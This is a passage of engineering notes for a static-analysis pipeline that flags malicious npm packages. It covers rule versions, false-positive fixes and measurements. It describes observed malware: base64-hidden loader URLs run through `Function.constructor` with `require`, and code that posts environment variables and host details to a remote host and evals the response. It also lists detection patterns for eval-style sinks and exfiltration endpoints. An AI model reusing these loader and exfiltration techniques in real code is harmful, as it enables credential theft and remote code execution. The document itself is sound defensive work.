- **MEDIUM, weight 3** (`RegexRule.capped`, `RUN_NOTE`) when the file can run code (`_can_run`)
  but nothing ties that to this template: `eval` in any form, the `Function` constructor (not
  the `Function("return this")` polyfill), `vm`, `child_process`/`worker_threads`/`vm` named as
  a module, `execa`, a child process started by name (`execSync(`, `spawn(`, `fork(`, …),
  `_compile`, `new Worker`, or a `require`/`import` of anything but a plain string literal in a
  file that writes files. This is searched outside the template's own text (its `${…}`
  substitutions count as code), so a blueprint whose script runs `execSync` is not its file
  running it. A template whose ends aren't found leaves the whole file to search.
- **LOW** only in a file with none of that (`TEMPLATE_NOTE`).

MEDIUM, not HIGH, for the fallback: it reports the version on its own (`REPORT_SEVERITY`;
the rule is not `WEAK_ALONE`), which is what a missed `eval` would cost, and it doesn't claim
a call that the rule never tied to the text. Following every way of handing a string over (a
returned value, an object, a quoted argument, a path built in code) to earn HIGH would be the
same chase v13 lost. `capped` matches have their own `MAX_MATCHES_PER_RULE` beside the HIGH
and LOW ones, so a file's first blueprints never use up the matches a real call after them
needs.

Measured: the live case, `@eggysh/cli@0.0.1` and `@eggysh/core@0.0.1` (offline replay of
`20261218T032433Z-npm` from the step-4 replay copy), keeps all eight matches LOW: their
`dist/blueprints/*.js` files have no sink outside the blueprint text. cli stays unreported,
and core stays reported on `static.webhook-placeholder` only, as after W13h. Not measured on
the 24-run window or DataDog: v14 only raises (v13's LOW to MEDIUM or HIGH) and never lowers,
so it can add reports and cannot lose one. Known limits: a file that writes the script and
leaves the running to another file or to an install hook (`postinstall: node out.js`) is LOW
here (Stage 3's install rules read the hook); a sink inside another escaped template of the
same file counts as the file's own (MEDIUM, the safe side).

**v15: more ways of running a string** (re-review of the ultrareview of #7, 2026-12-23). v14
promised LOW only where nothing in the file can run code it is handed, but `_CAN_RUN` knew
the `Function` constructor only when called by that name (`Function(`), and a non-literal
`import(` counted only beside a file write. So a blueprint run by
`Reflect.construct(Function, [s])()`, `Function.apply(null, [s])()`, `const F = Function`,
the `AsyncFunction` constructor (`Object.getPrototypeOf(async function () {}).constructor`),
`(() => {}).constructor(s)`, `globalThis[["ev", "al"].join("")](s)` or
`import("data:text/javascript," + encodeURIComponent(s))` (which runs code without writing a
file) stayed LOW, weight 1. v15 adds: `Function` used as a value (not `Function(`,
`Function.prototype`, `.name`, `.length`, `instanceof Function`, `=== Function` or a
TypeScript `: Function)` parameter type), a call of any `.constructor(` but `this`'s, a
function literal's `.constructor`, a call of a computed member of the global object with a
non-literal key, `import("data:...")` and a `data:` URL string of JavaScript anywhere in the
file. These make the match MEDIUM, as any other sink outside the template does; HIGH still
needs a tie from the template to the sink. What only names `Function` or reads a
constructor (`Function.prototype.call.bind`, `Object.getPrototypeOf(o).constructor.name`,
`new this.constructor()`, `window[name] = cb`) leaves it LOW (test). Not measured: v15 only
raises LOW to MEDIUM; W13h's `@eggysh` blueprints, as their test models them, stay LOW.

### `exfil-endpoint` forms checked against the first live day (2026-10-30; no change)

On `20261029T221803Z-npm`, 128 reported versions were HIGH through this rule alone, and live
benign code mostly matched it as `api.telegram.org/bot${token}`, a bare `".trycloudflare.com"`
or a list of ngrok's region hosts. Measured on `vm-day1`'s 1,181 samples with a match:

- **Telegram only with a literal bot token, tunnels only as a concrete host:** 30 malicious
  samples no longer match, 29 of them caught by nothing else, against 4 benign. Rejected:
  malware builds the URL from a variable just as often as benign code does.
- **ngrok's region hosts only** (`ap`, `au`, `eu`, `in`, `jp`, `sa`, `us` before
  `.ngrok.io`; nobody can register them as a tunnel): would clear 9 live reported versions
  (6 packages), and was briefly adopted as v4. The `stage2-rules` evaluation then lost 11
  malicious samples (2,169 -> 2,158 forwarded; `gina`, `cro-pricing`, `edgeone`, ...) that
  carry such lists and nothing else Stage 2 sees. The per-sample scan that said "no sample has
  one" only counted host labels of 3 or more characters. Reverted to v3.

### Hidden URLs and code handed `require` (2026-10-30, `vm-day1`)

The 43 samples above (pino clones named `chai-as-*`, `chai-await-*`, `aligners`,
`argon-web3-chain`, `core-pino`, ...; all new packages, no install hook except `js-prettier`)
were caught by Stage 2 only through the Slack placeholder in a template they copied. Read
statically, what they do is a remote loader, in two variants:

- **28 samples** (`lib/caller.js` or `lib/initializeCaller.js`, called from `main`, or
  spawned detached by it; in `loading-session` the loader is missing from the sample): a URL
  stored as base64 (`atob("aHR0cHM6Ly9...")`, dressed up as
  `process.env.DEV_API_KEY`), fetched with axios, and the response run with
  `new Function.constructor("require", body)(require)`. The hosts are JSON bins
  (`jsonkeeper.com`, `npoint.io`, `jsonsilo.com`, `mocki.io`, `jsonstorage.net`).
- **14 samples** (`lib/writer.js`): strings hex-encoded behind a small decoder (`require`,
  `axios`, `post` and the URL), `{...process.env}` plus host name, user and MAC addresses
  posted (mostly to a `*.vercel.app` host), and the response passed to `eval`.
- **1** (`jsonlogbundler`) has neither: it runs `npm install` of a second package at runtime.

Neither variant matched a MEDIUM rule: `dynamic-code` is LOW and its pattern misses
`Function.constructor(`; `env-harvest` misses a spread with more keys. Two general rules were
added rather than a family signature:

- **`static.encoded-url`**: a whole string literal that decodes (base64, URL-safe base64 or
  hex) to printable `http(s)://` / `ws(s)://` text. Code has no reason to hide an address it
  means to use. The literal must be the whole string, so the same bytes inside a longer blob
  (inline source maps, SVG data URIs) don't count; a scan without that condition matched
  28 benign samples, all of them such blobs. The finding shows the decoded URL.
- **`static.function-require`**: `Function("require", ...)`, including `Function.constructor`
  and `new (Function.constructor)(...)`. Runtime-compiled code that is given the module
  loader can load `child_process` or `https` itself; that is what a second-stage loader needs.

Measured on `vm-day1` (before = the rules without these two):

| Predictor | A | A follow-on | B | B follow-on | Benign A / B (flagged) |
|---|---|---|---|---|---|
| `stage2-rules`, before | 71.5% | 84.0% | 49.9% | 50.7% | 8 / 3 |
| `stage2-rules`, after | 71.6% | 84.0% | **52.4%** | **53.9%** | 8 / 3 |
| `pipeline+3`, before | 89.4% | 29.5% | 66.0% | 22.8% | 5 / 14 |
| `pipeline+3`, after | 89.4% | 29.5% | **67.6%** | 22.8% | 5 / 14 |

- **End to end: 15 more first releases caught (597 → 612), no benign added.** The 43 were
  already forwarded through the placeholder; the gain is other families with the same
  loader: `encoded-url` alone 9 (`tailwindcss-setfavicon`, `vite-support-kit`,
  `vite-ts-icon`, `terminalcolor256`, `graphflowx`, ...), `function-require` alone 5
  (`alpha-replicator`, `express-session-handler`, `mongos-api`, `tw-modern-ui`,
  `vite-plugin-chunk-chop`), both 1 (`vite-enhancer-config`).
- **Of the 43, `encoded-url` matches 42 and `function-require` 27.** `webhook-placeholder`
  is now the only Stage 2 catch for one of them (`jsonlogbundler`), against one benign
  package (`@zerodot/discord`); whether it stays MEDIUM is open.
- **Stage 2 alone: +58 samples (1 A, 22 B, 35 B follow-on), no benign sample added and none
  lost.** Of the 1,500 provisional benign samples, neither rule fires on a forwarded one that
  wasn't already forwarded. The live day is the larger benign test; an encoded-URL literal in
  benign code (a config test, an obfuscated telemetry endpoint) is the expected false positive.
- `function-require` uses possessive quantifiers: the first version backtracked quadratically
  on `Function` followed by a long whitespace run (a stall a package could cause).

### Live trial

Run `20261028T004851Z-npm` (3,687 changes, about 80 minutes of publishes):

- Stage 1 forwarded 1,124 changes: 596 watched, 259 new packages, 256 grown, 13 flagged.
- These formed 749 batches (1,243 versions).
- Stage 2 took 2 min 20 s and downloaded 794 MB (about 14 GB a day).
- 173 versions were over the size cap, and 1 tarball was already gone (404).

Six versions were flagged, all by `exfil-endpoint` or `obfuscated`, and all looked benign on
inspection. Two were real false-positive patterns, which v2 of `exfil-endpoint` fixes:

- **A docs placeholder:** `hooks.slack.com/services/...` in `@bike4mind/cli`. Webhook URLs now
  need an id.
- **An identifier match:** `requestbin` inside `OscoreRequestBinding`. It now needs a dot.

The rest were:
- a Telegram bot client (`woml-cli`);
- a tunnel-host allow-list (`agentiqa`);
- an obfuscated asset bundle (`interboard-assets`).

These are the expected cost of HIGH-recall rules; Stage 3 and Stage 4 scoring are where they
should be separated.

## Capture of dropped versions (decision 0024)

Stage 2 reads only what Stage 1 routes to it. Right after it, `collect` captures the tarballs
of the small versions Stage 1 dropped, so a late OSV label on one of them still finds the
code: every version that no batch holds (its package had no forwarded version) with a declared
unpacked size of at most 1 MiB (`stages/capture.py`, `CAPTURE_MAX_UNPACKED`). They are fetched
and integrity-checked like Stage 2's, into the same blob store and immutable index, and
recorded in the run's `capture-snapshot.json` (`capture.json`: counts and what wasn't
captured). Since step 3 (W10) the diff base of each captured update (its `change.previous`
tarball) is captured with it, so a labelled gate-1 miss can be replayed offline through the
full analysis (`kitsunox funnel replay`). Nothing is extracted or analysed. Network failures are
retried once in the tick, then left; a full disk stops the capture like a stage.

Since 2026-12-29 dropped versions of 1 to 16 MiB declared, and bases over 1 MiB, are captured
after the small ones, within limits (`CAPTURE_LARGE_*`): 8 GiB declared a run, smallest first
(ten versions of a package at a time), versions before bases; no download started after 300 s or
with under 100 GiB free. A stored tarball is recorded whatever the limits, one whose blob can't be
read fails alone, and any other error ends this band only (`large.error`). They are recorded in `capture-large-snapshot.json`, and `capture.json` counts what was
skipped and why (`large.skipped`). The live decision ledger takes the `tarball` and
`base_tarball` of all these
versions from the capture. See [0024](../decisions/0024-capture-dropped-tarballs.md) and its
addenda.

## Tarball retention

Tarballs fetched by the pipeline go into `data/blobs` and follow
[0023](../decisions/0023-retention-by-data-class.md): 30 days after the newest run that fetched
them when the stored blob is at most 1 MiB, 7 days when larger or when only the capture of
dropped versions of 1 to 16 MiB fetched it (4 on the VM), and indefinitely for packages
named in OSV records (pruning pins them from the run's `static-snapshot.json`,
`capture-snapshot.json` and `capture-large-snapshot.json`); the label hold
keeps reported, audited-and-flagged (W10), sampled and labeled versions' tarballs longer. A
partial read's re-pack is recorded under the tarball's URL, so it is kept, pinned and held
the same way (decision 0021). The
immutable index is a fetch cache only: an entry whose blob no run references is deleted with
the blob. Evaluation tarballs live in their own store and are not pruned.

## Step 4 review fixes (2026-12-21)

A review of step 4 confirmed these defects in Stage 2; each fix has a test that fails
without it, and each rule whose findings change has a new version.

- **Quadratic scans.** `util/sketch.py`'s tokeniser read an unclosed comment, string or
  template once from every start (a 90 KB file with an unclosed `/*` took 119 s): comments
  and strings now match possessively and end at the input's end (`(?:\*/|\Z)`), so each is
  read once. Closed ones tokenise as before; an unclosed one now becomes one token to the end
  of its line (strings) or file (comments, templates), so a malformed file's sketch, and its
  link keys, can differ from what the deployed code stored. `static.encoded-blob`'s source
  markers (a Rust `impl`, a Go `func`, a C function, Java's `private`/`protected`) bound their
  bracket runs at 200 characters (v4).
- **Fonts and gzip.** A font collection (`ttcf`) whose table directories share bytes or
  overlap is broken (`_Broken`), not a font whose end is the last directory's; each
  collection's directories are read in offset order. A gzip file of many members is
  decompressed in pieces (64 bytes, doubling to 1 MiB), so a member's cost is its own length:
  100,000 one-byte members no longer cost 100,000 decompressor starts on the whole rest.
- **Programs that don't run.** `util/formats.program_format` reads an ELF object file
  (`ET_REL`) or core dump (`ET_CORE`) and a Mach-O object, core or dSYM companion as no
  program: node-gyp's `.o` leftovers were HIGH `static.disguised-file` findings.
  `static.disguised-file` v4 takes `.pyd`, `.out`, `.debug` and `.bundle` as programs' names;
  `code.shipped-exe-run` v2 reads the same test.
- **The global-object lookup.** `Function("return this")()`, the polyfill every bundler
  ships to find the global object, is no dynamic code: `static.disguised-file` v4 and
  `static.encoded-blob` v4 apply `DynamicCode`'s exemption, as `static.dynamic-code` does
  (for E1 only until v6: E2's run test still counted it; fix loop F7).
- **SVG namespaces.** `static.format-mismatch` v2 removes `www.w3.org` namespace URLs from an
  SVG's script before it looks for network use: every interactive SVG names its namespace.
- **Self-publishing.** `static.self-publish` v2 counts a renamed package only when the value
  is not a fixed string (a GitHub Packages scope, a name typed in) and is not the old name with
  something added, on an object the file writes back (`JSON.stringify(target`, `writeJson`).
  An error class's `this.name = ...` is no rename.
- **Hosted pages.** `static.html-redirector` v3: a script that exports something
  (`module.exports`, `export ...`) is a library that navigates when its caller asks, not a
  hosted page: a three-file OAuth helper that sends the user to GitHub's authorize URL was
  MEDIUM on every release.
- **Escaped templates that run.** `static.exfil-endpoint` v13 keeps v12's LOW for a URL in
  an escaped template only when the template holding it is not run: handed to `eval`,
  `Function`, `vm` or a child process (directly or through the name it is assigned to), or
  written to a file that is then loaded or run, it stays HIGH. Written out only, it is LOW.
  v14 (ultrareview of #7, 2026-12-23) keeps that LOW only in a file with nothing that runs
  code, and makes it MEDIUM in a file that can
  ([above](#exfil-endpoint-v14-escaped-templates-in-a-file-that-can-run-code-ultrareview-of-7-2026-12-23)).
- **Canary calls through a name.** `npm.canary-callback` v3: `lang.at_load.network_calls`
  follows a local name for a network function (`const g = https.get`, `const { get } =
  require("https")`, `axios.post.bind(axios)`, an object's name read as what it holds) and a
  method called at load (`o.run()`, a class's method on `new C().run()`). v4 (ultrareview of
  #7, 2026-12-23) counts any call into a network module and DNS queries
  ([above](#callback-canaries-npmcanary-callback-2026-11-13)).
- **Install fingerprint v2.** `funnel.install_fingerprint` also hashes the package.json fields
  the install code (or a tool it runs: `prebuild-install`, `node-pre-gyp`) reads and the
  shipped data files it names (decision 0035's addendum). Gate 2's `install-code:unchanged`
  stratum reads it (`GATES_VERSION` 4). Fingerprint v3 (ultrareview of #7, 2026-12-23) adds
  what the install rules read without the code naming it (`GATES_VERSION` 5,
  [ast.md](ast.md#ultrareview-of-7-2026-12-23)).
- **Deep trees.** tree-sitter keeps a query's start depth in 16 bits, so on a tree deeper than
  65,535 every query is quadratic. Files whose parse tree is deeper than `MAX_QUERY_DEPTH`
  (60,000) are read as a parse error (`lang/cursor.py`), and every query cursor is limited to
  that depth.

## Fix loop F1 (2026-12-24)

Stage 2's markers ran in quadratic time on crafted text (review of #6, R6-3; ultrareview #9,
U9-7), a JSON file could raise `RecursionError` (K-5), and every rule now runs under a
per-package guard ([decision 0038](../decisions/0038-per-package-guards.md)).

- **Linear script and source markers (R6-3).** `script_in`, `script_language` and
  `classify` read attacker text (a format's tail, an embedded run, a decoded blob). Every
  line-start marker (shell `export`/`if`, Python `import`/`from`/`def`, batch, Rust `use`, C
  `#include`, Java/C# `using`/`import`) indented with `^\s*`, which ran across every blank
  line from each line start: a PNG's magic and 50,000 newlines took 93 s. They indent with
  `[ \t]*` now. The JavaScript `import ... from` marker reads at most 64 possessive words
  (`import ` repeated took 10-21 s for 140-190 KB). `static.format-mismatch` v3,
  `static.disguised-file` v5, `static.encoded-blob` v5 ([decision 0033, addendum
  2026-12-24](../decisions/0033-file-type-vs-contents.md)).
- **JSON nested past the parser (K-5).** `json.loads` raised `RecursionError` on `[` x
  100,000 under a claimed binary name (`static.disguised-file`) and on a `package.json`
  nested that deep (every reader of it). `util.jsonsafe.loads` reads them with containers
  past 128 levels cut to `null` (malformed JSON still raises `ValueError`), and so do the
  `package.json` readers of Stages 2-4 (`entry`, `install`, `repo`, `links`, `gitdep`,
  `hosted_page`, `artifact`, `native_load`, `agent_config`, `rules/static`). A manifest a
  record stores (`Packument.snapshot`) is cut the same way: pydantic refuses a value nested
  ~200 deep, so the stage that wrote such a snapshot failed.
- **`VOLATILE` is linear (U9-7)**, and a named data file over 1 MiB is hashed unmasked:
  install fingerprint 5, `GATES_VERSION` 7 ([decision 0035, addendum
  2026-12-24](../decisions/0035-install-code-change-not-state.md)).
- **Guards.** Each file rule (`_matches`), each artifact rule, gate 2's reading of a version
  (`_facts`, `LoadedFiles`, the code diff) and each new content's matching run under
  `core.guard`: an exception is a **`static.unanalysed`** match or finding, MEDIUM 3, never
  lowered as documentation, a test file or "in the previous version" (file rules read only
  new content), and never cached. A failed gate 2 reading leaves the version without code
  facts (`no_base` "files not read"), so it can't be `install-code:unchanged`.

Tests: `tests/rules/test_linear_markers.py`, `tests/util/test_jsonsafe.py`,
`tests/core/test_guard.py`.

## Fix loop F2 (2026-12-24)

Two Stage 2 rules took time in the product of two counts in one file (review of #8: R8-5,
R8-8), and a reader `npm.canary-callback` uses kept memory in the product of nesting depth and
file size (ultrareview #9: U9-9). Stage 2 has no time limit per file, so one crafted file
stalled the tick. See also [decision 0038, addendum
2026-12-24 (F2)](../decisions/0038-per-package-guards.md#addendum-2026-12-24-fix-loop-f2-budgets-that-read-conservatively).

- **`static.html-redirector`: declarations indexed once (R8-5).** `value_head`, which follows a
  navigation's, send's or `document.write`'s value to the declarations of the name it starts
  with (two hops), compiled a regex per name and scanned the whole file per declaration
  found, from every site: 20 sites and 3,000 `var a=b` (27 KB) took 118 s, and the 64 KB cap
  allows about 2,000 x 2,000. `hosted_page.Values` finds every declaration in one pass (name
  -> where each value starts, in order: the same starts one search per name found) and
  memoises each name's head per hop count; the three shapes share it. 10 sites x 2,000: 6.7 s
  -> under 0.01 s. Same heads (a generated-input test against the old reading), so **no
  version change** (v3).
- **`static.self-publish`: what is written back, read once (R8-8).** `_renamed` searched the
  whole file for `JSON.stringify(X` or a `writeJson`-style call with `X` for each
  `X.name = <computed>` it met: 5,000 minified `e.name=t` (189 KB) took 13 s, and a bundled
  release tool of a few MB tens of minutes. `self_publish.written_back` reads the set of
  targets written back in one pass (the same rules: `X` not followed by a member, `\b` after
  it, within 200 characters of the call's `(`), and each assignment is a set lookup:
  under 0.01 s. Same matches (a generated-input test against the old reading), so **no
  version change** (v2).
- **`npm.canary-callback` v6: no copies of bound values (U9-9).** `lang.at_load.
  _network_aliases` kept the text of each name's first value (and decoded every value's text
  on the way), and a value holds every declaration nested in it: 2,000 nested functions
  (45 KB) peaked at 47 MB holding 45 M characters, a 1.2 MB file about 10 GB, inside a tick
  capped at 13 GB. `_Bindings` keeps each name's value node and reads it once, as its readers
  need it: a network module reference's text (`require("https").request`, taken apart by
  `_module_names`), else only whether it names an HTTP client (`_HTTP_CLIENT`) or DNS
  (`_DNS_CLIENT`), the only searches made of it. A value over `MAX_VALUE_TEXT` (4 KiB) is not
  decoded: the file's bytes are searched for those words once, and a value holds one when a
  match lies inside it (ASCII case and word rules instead of Unicode's: the only
  difference). 2.3 MB peak for the 45 KB file.

## Fix loop F3 (2026-12-24)

`npm.canary-callback` v7, from ultrareview #9 (U9-1, U9-2); the Stage 3 flows' network sinks
changed in the same fix loop ([ast.md](ast.md#fix-loop-f3-2026-12-24)).

- **A file too deep to read counts as calling (U9-1).** `network_at_load` parsed through
  `lang.cursor.parsed`, which gives a file nested deeper than `MAX_QUERY_DEPTH` (a 61,000-term
  `"a"+"a"+...` chain, about 250 KB) as a stand-in tree with no calls: "no network call at
  load", so the canary was dropped, while a file too large to parse counted as calling. Such
  a file now counts as reaching the network too (decision 0038: what can't be read is never
  "clean"); the host must still be a canary host outside a comment.
- **Every binding of a name, and the name itself (U9-2).** v3-v6 read a method's object as
  the text of its name's first binding only (`_Bindings`), so `let https = null; try { https
  = require("https") } catch {}` (first binding `null`) or `const lib = require("https");
  const https = lib` (first binding a name) and then `https.get(...)` was no network call,
  where v2 read the object by its own name. `_Bindings` now keeps a name's first
  `MAX_BINDINGS` (8) values, reads names bound to names `MAX_ALIAS_HOPS` (4) deep (a cycle
  reads as the name alone), and adds the name's own text, as v2 did; `_module_names` takes a
  network module from any of them (`let d; d = require("dns"); d.resolve(h)`). A name bound
  only to stores (`new Map()`, `store`) is still no client.

Tests: `tests/lang/test_network_sinks.py` (U9-1, U9-2), `tests/ecosystems/npm/test_canary.py`
(a beacon in a file too deep to read fires).

## Fix loop F5 (2026-12-24)

`static.self-publish` v3 and `static.html-redirector` v4 (review of #8: R8-17, R8-18, R8-19,
R8-22, R8-23; ultrareview #9: U9-3); the agent-configuration flows changed in the same loop
([ast.md](ast.md#fix-loop-f5-2026-12-24)). See [decision 0038, addendum 2026-12-24
(F5)](../decisions/0038-per-package-guards.md#addendum-2026-12-24-fix-loop-f5-static-rules-read-where-code-runs).
Each case was reproduced at `be3d039` (this loop's F4) by a test in
`tests/rules/test_self_publish.py` or `tests/ecosystems/npm/test_hosted_page.py`; the benign
twins pass there and here.

- **The written-back object must feed a write (R8-17).** v2's `_renamed` needed `X.name =
  <computed>` and a `JSON.stringify(X` anywhere in the file: in a minified release helper,
  `function a(e,t){e.name=t}` and `function b(e){return JSON.stringify(e,null,2)}` share the
  name `e`, and a script that publishes the version it is given was MEDIUM. v3 ties the
  stringify to a file write (above). `self_publish.written_back` still reads the file once:
  the writes' argument windows are merged and searched by bisection, the names given values
  (`x = `) and the names writes are given are each one pass. The per-platform publisher and
  the scaffolder with a `publish` subcommand still fire (known limits): skipping writes into
  subdirectories would skip the spam that writes its copies there, and requiring the rename
  and the publish in one function would skip a spammer that splits them; the explanation no
  longer claims the republished package is the file's own.
- **Commands, runners and copies (R8-22).** Above. Each reader is one pass over the text:
  the declared commands on the first runner call, aliases once, and calls of an alias by a
  set lookup; a spread or `Object.assign` copy's object is read to its next brace.
- **Hosted pages (R8-18, R8-19, U9-3, R8-23).** [Version 4](#version-4-fix-loop-f5-2026-12-24):
  a library's sites count only where they run at load, IIFE and AMD builds are libraries, more
  navigation forms, joined, decoded and partly built URLs, SVG pages, and the size cap without
  inline `data:` payloads. The at-load test parses a library's script once (it is at most 64
  KiB) and is asked only of sites that matched; nested functions past `MAX_DEPTH` count as
  running.

Not measured on live data (the fix loop runs no replay). Expected effect: R8-17, R8-18 and
R8-19 each remove a benign shape the review reproduced (`@pigman18/magpie-marvis` and
`@oyun/clone-guard` were live fires near these kinds; whether v3 and v4 drop them is not
measured); R8-22, U9-3 and R8-23 are recall-side.

## Fix loop F6 (2026-12-24)

File types, formats and disguised files: the review of #6 (R6-7, R6-10, R6-11, R6-12, R6-20)
and three false-positive shapes W24 found (K-6). Tests: `tests/rules/test_formats_disguises.py`
(each case failed before the fix, at `add3405`).
[Decision 0033, addendum 2026-12-24 (F6)](../decisions/0033-file-type-vs-contents.md).

- **`static.format-mismatch` v4.**
  - *Archives under image names (R6-7).* `check` left every file `disguised-file` reports to
    it, archives too: a ZIP with a capable script after its end was HIGH as `x.zip` and LOW
    (an archive under an image's name) as `x.png`. Only a script disguise is left now; an
    archive is still inspected, so both rules report it.
  - *Walkers that trusted the attacker (R6-10).* A WOFF or WOFF2 ends where its tables,
    metadata and private data end (WOFF2: its table directory, a collection's directory,
    then `totalCompressedSize` bytes), not at the header's length, which an attacker can
    stretch over an appended script; a length short of the tables is a broken structure. A
    PDF ends at a `%%EOF` only when every part after the first starts like an incremental
    update (`util.formats.pdf_ends`), so `PDF + script + //%%EOF` has the script trailing,
    and each update between two `%%EOF`s is read for a script (one dressed as an update with
    a `%` comment line is HIGH too). A PNG's `tEXt`, `zTXt` and `iTXt` chunks (inflated, at
    most 4 MiB in all; past that `stored-unread`, MEDIUM) and a GIF's comment, plain-text and
    application extensions (sub-blocks joined: no run of one was longer than 255 bytes, so
    `EMBEDDED_MIN` 256 never read them) are read as text (`util.formats.stored_text`).
    Printable runs past the first 32 are read joined, not dropped, and so are PDF updates
    and stored texts past the first 32 (bounded work: 200,000 `%%EOF`s or 100,000 GIF
    comments read in well under a second, and decoys can't push a script out). An SVG
    handler value whose quote never closes runs to the end of the file once. Checked on the one real
    WOFF2 on this machine: its tables end at its header's length (18,096 bytes).
  - *Binary padding before a trailing script (R6-11).* A tail whose first 8 KB read as
    binary was `trailing-data` INFO whatever followed; it is now read by its printable runs
    of 64+ characters (the first 32 one by one, the rest joined), like `_broken`.
  - *SVG event handlers (R6-12).* An `on...=` attribute or an `href`/`xlink:href` to
    `javascript:`, after whitespace, a quote or `/` (`data-onload=` and `button=` are none),
    runs a script as a `<script>` does, judged by its value with JavaScript's forms. An
    interactive `.svg` with `onclick='toggle(evt)'` is LOW 1; with `fetch(` or a URL, MEDIUM.
- **`static.disguised-file` v6 (R6-20, K-6).** A program's own name may end in a version or a
  platform after its last dot (`program_suffix`: each `-`-separated part a number, `x` or a
  platform word): Prisma's `query-engine-debian-openssl-3.0.x`, `bin/python3.12`,
  `molnos-run.x86_64` (W24's replay), `esbuild.linux-x64` are no longer HIGH. `.a` is a native
  name, and a fat Mach-O whose slices are all `ar` archives or Mach-O object, core or dSYM
  files is no program (`util.formats.program_format`; `@bipopush/react-native`'s fat `.a`,
  W24's held-out slice). A slice past the bytes read (a partial read's head) or one that is
  anything else counts as a program, as before. An ELF named `.js`, `.txt`, `.dat` or any
  other extension is still HIGH. `code.shipped-exe-run` v5 reads the same test.
- **`static.padded-code` v3 (K-6).** Stage 2 gives the rule the text with its NUL bytes
  (`reads_nul`, as `static.nul-in-source`), and a run needs 100 spaces or tabs not counting
  NUL bytes. A Joplin plugin (`.jpl`, a tar archive that reads as text) was MEDIUM: the
  header's NUL-filled fields, read as spaces, then the next file's code. A NUL byte takes no
  room on screen, so it pushes nothing out of sight; tabs interleaved with NUL bytes still
  count.
- **Limits.** A PNG's compressed text past 4 MiB is reported as unread, not read. A
  real incremental PDF update whose objects hold JavaScript (a form's `/JS` action) would
  read as a script in place of an update; none was seen. `ld.lld` and other program names
  whose last dot is followed by a word that is neither a version nor a platform are still
  read as an extension (rare; not measured). Not measured on live data or a replay.

## Fix loop F7 (2026-12-24)

Encoded volume and an oversized file's tail (review of #6: R6-13, R6-15, R6-16, R6-18, R6-21);
the Stage 3 items of the same loop are in [ast.md](ast.md#fix-loop-f7-2026-12-24). Tests:
`tests/rules/test_encoded_f7.py` (13 of its 19 cases fail at `24e0b32`; the rest are benign
twins). [Decision 0034, addendum 2026-12-24 (F7)](../decisions/0034-encoded-volume.md).

- **`static.encoded-blob` v6.**
  - *Encodings the way tools write them (R6-13).* Segments came only from unbroken runs, so
    base64 wrapped at 76 or 64 columns (the default of `base64` and `openssl`) in a template
    literal gave nothing: 1.6M wrapped characters and `eval(Buffer.from(p,"base64"))` were
    `unexplained = 0`, a wrapped zlib payload no E1. `util.encoded` now reads a **wrapped** run
    (lines of one width, 40 or more, the first and last no longer; indentation allowed; 200+
    characters in all), arrays **in chunks** (`[...],[...]`, `a.push([...])`: arrays of 16+
    values 0-255 at most 48 characters apart, 256+ values in all) and of **hex numbers**
    (`0x4d`), and literals added with **`push`** (8+ pieces of 4+ characters, read as a
    chain). A wrapped run after a `-----BEGIN ...-----` header (a certificate bundle, a key)
    has the media type `application/x-pem-file` and is explained when it decodes to binary
    data (DER), so CA bundles shipped as `.pem` or in JavaScript add no volume.
  - *The polyfill in E2 (R6-15).* E2's run test (`RUN_CALL`) still counted
    `Function("return this")`, so 1M+ characters of model weights in a bundle with core-js's
    global lookup and `String.fromCharCode.apply` were MEDIUM "decoded and run". The run test
    (`runs_code`) now leaves out the polyfill, as E1 and `static.dynamic-code` do. Bare
    `fromCharCode` stays a decoding call: E2 needs a real `eval`, `new Function(code)`, `vm`,
    `_compile`, `execSync`, `spawn` or `child_process` besides.
  - *Decoys in the decoded places (R6-16).* 64 image `data:` URIs larger than a payload took
    every decoded place, and a 332-character `eval(Buffer.from("...","base64"))` dropper was
    never decoded. The places go first to segments a decoding call is handed (`atob(`,
    `Buffer.from(`, `fromCharCode(`, `decode...(` right before the literal; at most a third),
    then to the largest (a third) and to the largest whose `data:` type doesn't explain them (a
    third), the rest by size. A payload under an image type that is among the largest is still
    decoded. Known limit: in a file no decoding call reads (a data file another file loads), 64
    larger plain decoys still push a small payload out; it then counts in the volume.
- **`static.text-reading` v4 (R6-18).** The last 2 MiB excerpt of a file over 16 MiB usually
  started inside a base64 run (an Emscripten bundle's WebAssembly `data:` URI), misaligned and
  without its `data:` head, so ~2M characters were "binary data nothing explains" (LOW 3) where
  the same text read whole had none. The excerpt now starts after the rest of a run that crosses
  its start (`stages.static._run_end`): that run continues from the unread middle. The file is
  `static.oversized-source` all the same (MEDIUM when its install or entry code loads it), the
  signal that it was not read whole.
- **`static.file-demotion` v6 (R6-21).** glTF models (`.gltf`: JSON whose buffers are
  embedded `data:application/octet-stream` URIs of vertex data) and Jest snapshots (`.snap`)
  are plain data for E3: `examples/models/Duck.gltf` and `test/__snapshots__/*.snap` were
  MEDIUM 3 "encoded data nothing explains, where nothing should need it". Their volume is
  still LOW 1-3 like the same file under `assets/`.
- **Not measured** on live data or a replay. R6-13 can only add segments (more LOW volume, and
  E1 on payloads it hides); the PEM exemption and R6-15, R6-18, R6-21 can only remove
  findings; R6-16 changes which 64 segments are decoded only in files with more than 64.

## Review round 1 of the fix loop (2026-12-24)

The Stage 2 items of a review of the F1-F8 fixes; the Stage 3 items are in
[ast.md](ast.md#review-round-1-of-the-fix-loop-2026-12-24). Tests:
`tests/rules/test_round1_rules.py`, `tests/ecosystems/npm/test_round1_npm.py`; each
reproduction fails at `3790315` (F8), the twins pass there and here. [Decision 0038, addendum
2026-12-24 (round 1)](../decisions/0038-per-package-guards.md), [decision 0034, addendum
2026-12-24 (round 1)](../decisions/0034-encoded-volume.md).

- **`static.self-publish` v4 (round1-2, round1-13).** v3's tie (R8-17) counted a
  `JSON.stringify(X` inside the write's arguments, or one that was exactly the value of a name
  the write is given, so `Buffer.from(JSON.stringify(pkg))`, a template, `"" +
  JSON.stringify(pkg)` and `{ body: JSON.stringify(pkg) }` written as `out.body` silenced the
  spam family's republisher. A stringify now feeds the write when it is anywhere in the value
  of the nearest assignment before it (no `;` between, at most 300 characters) to a name the
  write is given, members included. A stringify in another statement (R8-17's minified
  helpers) still feeds nothing. And `written_back` kept every prefix of a target path at a
  word/`$` boundary: `a$a$...` held L^2/2 characters (770 MB for a 40 KB file, past any guard).
  Each stringify now adds at most 8 boundaries within its first 256 characters, and past 1 MiB
  of targets every target counts as written back (conservative). A stream's `.end(
  JSON.stringify(...))` is still no write (it wasn't in v2 either).
- **`static.encoded-blob` v7 (round1-22).** E3 raises a volume in a documentation or test path
  under a name that is neither code nor plain data; v6's new segments (byte arrays, wrapped
